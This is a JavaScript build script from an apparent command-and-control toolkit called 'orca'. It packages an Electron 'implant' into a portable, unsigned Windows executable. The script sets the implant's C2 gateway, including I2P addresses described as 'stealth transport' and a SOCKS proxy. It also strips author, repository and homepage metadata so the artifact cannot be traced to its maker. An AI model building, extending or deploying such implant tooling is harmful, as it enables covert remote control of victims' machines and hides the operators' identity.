import fs from "fs/promises";
import path from "path";
import { exec, spawn } from "child_process";
import { fileURLToPath } from "url";

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);

function run(cmd, cwd) {
  return new Promise((resolve, reject) => {
    // Stream output live when run from a real terminal (CLI builds);
    // otherwise capture quietly (e.g. builds launched from the TUI).
    if (process.stdout.isTTY) {
      const child = spawn(cmd, {
        cwd,
        shell: true,
        stdio: "inherit",
        env: process.env
      });

      child.on("error", reject);
      child.on("close", (code) => {
        if (code === 0) resolve();
        else reject(new Error(`command exited with code ${code}`));
      });
    } else {
      exec(cmd, { cwd, shell: true, maxBuffer: 64 * 1024 * 1024 }, (err, stdout, stderr) => {
        if (err) reject(stderr || err);
        else resolve(stdout);
      });
    }
  });
}

async function findExe(dir) {
  const entries = await fs.readdir(dir, { withFileTypes: true });

  for (const e of entries) {
    const full = path.join(dir, e.name);

    if (e.isDirectory()) {
      const found = await findExe(full);
      if (found) return found;
    }

    if (e.isFile() && e.name.endsWith(".exe")) {
      return full;
    }
  }

  return null;
}

export async function buildArtifact(name) {
  if (!name) throw new Error("Name parameter required");

  const root = __dirname;                 // .../orca/utils
  const srcDir = path.join(root, "..", "src");
  const buildsDir = path.join(root, "..", "builds");
  const pkgPath = path.join(srcDir, "package.json");

  await fs.mkdir(buildsDir, { recursive: true });

  // Snapshot the original package.json so we can restore it afterwards.
  const originalRaw = await fs.readFile(pkgPath, "utf8");

  const outDir = path.join(buildsDir, `__${name.toLowerCase()}_out`);
  const finalDir = path.join(buildsDir, name);
  const finalExe = path.join(finalDir, `${name}.exe`);

  // Clear any stale working/output folders from a previous run.
  await fs.rm(outDir, { recursive: true, force: true });
  await fs.rm(finalDir, { recursive: true, force: true });

  try {
    // 1. Patch src/package.json for this artifact (name / build / gateway).
    const patched = patchPkg(JSON.parse(originalRaw), name);
    await fs.writeFile(pkgPath, JSON.stringify(patched, null, 2));

    // 2. Build IN PLACE inside src/.
    //    Uses the existing src/node_modules directly, so it works on
    //    FAT32/exFAT USB drives (no NTFS junctions/symlinks required) and
    //    avoids re-copying the (large) node_modules tree on every build.
    const outDirCli = outDir.replace(/\\/g, "/");
    await run(
      `npx electron-builder --win portable --config.directories.output="${outDirCli}"`,
      srcDir
    );

    // 3. Locate the produced portable EXE (single file at the output root).
    //    Do NOT recurse first: win-unpacked/<name>.exe is only the small
    //    Electron launcher, not the final self-contained portable artifact.
    let exePath = path.join(outDir, `${name}.exe`);
    const exeStat = await fs.stat(exePath).catch(() => null);

    if (!exeStat || !exeStat.isFile()) {
      // Fallback: any .exe anywhere in the output tree.
      exePath = await findExe(outDir);
    }

    if (!exePath) {
      throw new Error("Built EXE not found");
    }

    // 4. Move it to its final destination.
    await fs.mkdir(finalDir, { recursive: true });
    await fs.copyFile(exePath, finalExe);

    console.log("✔ Build complete:", finalExe);
    return finalExe;
  } finally {
    // 5. Always restore the original package.json and clean up temp output.
    await fs.writeFile(pkgPath, originalRaw);
    await fs.rm(outDir, { recursive: true, force: true });
  }
}

function patchPkg(pkg, name) {
  const exeName = `${name}.exe`;

  // ---------- ROOT ----------
  pkg.name = name.toLowerCase();
  pkg.productName = name;

  // ---------- METADATA NEUTRALISATION ----------
  // A deployable artifact must never leak the framework/author identity:
  // neutral PE metadata only (no watermarks, handles or repo references).
  pkg.description = "";
  pkg.author = "Administrator";
  delete pkg.homepage;
  delete pkg.repository;
  delete pkg.bugs;
  delete pkg.url;

  // ---------- BUILD ----------
  pkg.build ??= {};
  pkg.build.win ??= {};

  pkg.build.productName = name;
  pkg.build.artifactName = exeName;

  // ---------- WINDOWS ----------
  pkg.build.win.target = "portable";
  pkg.build.win.executableName = name;
  pkg.build.win.artifactName = exeName;

  // Skip code-signing / metadata editing: no certificate is used, and it
  // avoids downloading winCodeSign (which fails on systems without
  // Developer Mode or admin privileges).
  pkg.build.win.signAndEditExecutable = false;

  // Remove conflicting fields
  delete pkg.build.win.publish;
  delete pkg.build.nsis;

  // ---------- GATEWAY (portable) ----------
  // Allow overriding the C2 gateway at build time via the ORCA_GATEWAY
  // environment variable (e.g. ORCA_GATEWAY=ws://192.168.1.10:3010, or an
  // I2P destination such as ws://<b32>.i2p:3010 for stealth transport).
  // Falls back to the gateway already defined in src/package.json.
  const gateway = process.env.ORCA_GATEWAY || pkg.config?.gateway;
  if (gateway) {
    pkg.config ??= {};
    pkg.config.gateway = gateway;
  }

  // ---------- I2P TRANSPORT (portable) ----------
  // The implant dials its LOCAL I2P router's SOCKS proxy; allow overriding
  // the proxy port at build time (e.g. ORCA_I2P_SOCKS_PORT=4445).
  const socksPort = process.env.ORCA_I2P_SOCKS_PORT;
  if (socksPort) {
    pkg.config ??= {};
    pkg.config.i2p ??= {};
    pkg.config.i2p.socksHost = process.env.ORCA_I2P_SOCKS_HOST || "127.0.0.1";
    pkg.config.i2p.socksPort = Number(socksPort);
  }

  return pkg;
}
// Self-run if called directly
if (process.argv[1] === fileURLToPath(import.meta.url)) {
  const name = process.argv[2];

  buildArtifact(name).catch(err => {
    console.error(err);
    process.exit(1);
  });
}